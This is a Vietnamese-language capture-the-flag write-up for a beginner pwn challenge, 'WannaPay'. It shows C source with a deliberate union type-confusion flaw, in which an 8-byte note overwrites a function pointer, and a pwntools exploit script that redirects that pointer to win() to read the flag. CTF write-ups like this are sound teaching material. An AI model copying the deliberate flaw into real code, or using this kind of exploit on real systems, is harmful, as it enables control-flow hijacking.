# WANNAPAY - FRESHMAN 2026
### Source code:
```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>

typedef void (*task_fn)(void);

enum slot_kind { SLOT_EMPTY = 0, SLOT_NOTE = 1, SLOT_HANDLER = 2 };

struct wallet {
    long balance;
    int  state;
    union {
        char    note[8];
        task_fn handler;
    } slot;
};

static struct wallet w;

void win(void) {
    char buf[128];
    FILE *f = fopen("/flag.txt", "r");
    if (!f) {
        puts("[!] /flag.txt is missing on the server. Please contact an admin.");
        return;
    }
    memset(buf, 0, sizeof buf);
    fread(buf, 1, sizeof buf - 1, f);
    fclose(f);
    printf("%s", buf);
    fflush(stdout);
}

static void greet(void) {
    puts("[*] Task done. Thanks for banking with WannaPay!");
}

static int menu(void) {
    char line[32];
    puts("");
    puts("==== WannaPay :: Freshman Wallet ====");
    puts(" 1. Write note");
    puts(" 2. Run task handler");
    puts(" 3. Check balance");
    puts(" 0. Logout");
    printf("> ");
    fflush(stdout);
    if (!fgets(line, sizeof line, stdin)) exit(0);
    return atoi(line);
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    w.balance      = 1000;
    w.state        = SLOT_HANDLER;
    w.slot.handler = greet;

    puts("Internal e-wallet for freshmen.");
    puts("To save precious RAM, your note and your task handler share the");
    puts("same storage slot. Handle with care!");

    for (;;) {
        switch (menu()) {
        case 1:
            printf("Enter note (up to 8 bytes): ");
            fflush(stdout);
            read(0, w.slot.note, 8);
            w.state = SLOT_NOTE;
            puts("[*] Note saved.");
            break;
        case 2:
            puts("[*] Dispatching task handler...");
            w.slot.handler();
            break;
        case 3:
            printf("[*] Balance: %ld WannaCoin\n", w.balance);
            break;
        case 0:
            puts("Bye!");
            return 0;
        default:
            puts("[!] Unknown option.");
            break;
        }
    }
}
```
- Challange này cung cấp cho em file binary + file code C.
- Em check bảo mật của file binary thì có kết quả sau:
<img width="1131" height="303" alt="2" src="https://github.com/user-attachments/assets/14758abf-118e-42e3-9814-fab3f14182b4" />

- Sau khi phân tích source code thì em hiểu qua flow của chương trình là in ra menu với 4 options là:
  + Write note
  + Run task handler
  + Check balance
  + Logout
- Cái em chú ý là struct wallet. Bởi bên cạnh lưu 2 thuộc tính balance và state của nó thì còn có thêm định dạng 
UNION -> slot
  + union: là kiểu dữ liệu cho phép lưu các thông tin thuộc tính như struct, nhưng nó sẽ tạo 1 vùng nhớ dùng chung cho các thuộc tính
  + Tức là note[8] và handler đều lưu trữ chung 1 vùng nhớ
- Để kiểm chứng kiến thức trên thì em sẽ đặt Breakpoint ngay phía sau hàm read() trước khi chọn Option 1 và nhập 8 bytes 'abcdefgh'
- Và em có kết quả sau:
<img width="1273" height="335" alt="1" src="https://github.com/user-attachments/assets/67bd0e6d-2e1d-4439-850f-ea4ee7b7de55" />
    + Toàn bộ vùng nhớ của slot đã bị note[8] chiếm và handler đã bị ghi đè
    + Vậy kiến thức trên đúng

- Bên cạnh đó còn có hàm win() -> sẽ đọc và in ra flag
- Mà handler là kiểu con trỏ hàm không tham số + Option 2 sẽ thực hiện hàm mà handler trỏ tới + handler chỉ được khởi tạo trỏ tới hàm greet() 1 lần duy nhất, thì em thấy được rằng nếu ta có thể thay đổi địa chỉ ở đó thành của hàm win() thì sẽ có flag.
  -> Vậy đây là key của bài toán
- Vì PIE tắt nên em chỉ cần tìm địa chỉ hàm win() là 0x401296 -> chọn Option 1 để nhập vào -> chọn Option 2 để thực thi hàm win().
- Script:
```
from pwn import *

exe = ELF('./chall', checksec=False)

context.binary = exe

info = lambda msg: log.info(msg)
sla = lambda msg, data: p.sendlineafter(msg, data)
sa = lambda msg, data: p.sendafter(msg, data)
sl = lambda data: p.sendline(data)
s = lambda data: p.send(data)
sln = lambda msg, num: sla(msg, str(num).encode())
sn = lambda msg, num: sa(msg, str(num).encode())

if args.REMOTE:
    p = remote('45.122.249.68',10333)
else:
    p = process(exe.path)

win_addr = 0x401296
sla(b'> ', b'1')
sa(b'Enter note (up to 8 bytes):', p64(win_addr))
sla(b'> ', b'2')

p.interactive()
```
- Trước tiên em chạy LOCAL để check thì được kết quả sau:
<img width="1575" height="542" alt="3" src="https://github.com/user-attachments/assets/37618db0-af39-4a77-8956-ba631fb7e48f" />
    + Vì 1 lí do nào đó mà flag.txt LOCAL em lại không mở được. Nhưng em biết được rằng hàm win() đã được thực thi.
- Sau đó em chạy REMOTE thì được flag chính thức:
<img width="1077" height="441" alt="4" src="https://github.com/user-attachments/assets/e7047ee8-5778-4903-a56a-ceb3c18fc6a3" />

-> Flag: W1{un10n_sl0t_c0nfus10n_pwn3d_th3_w4ll3t}
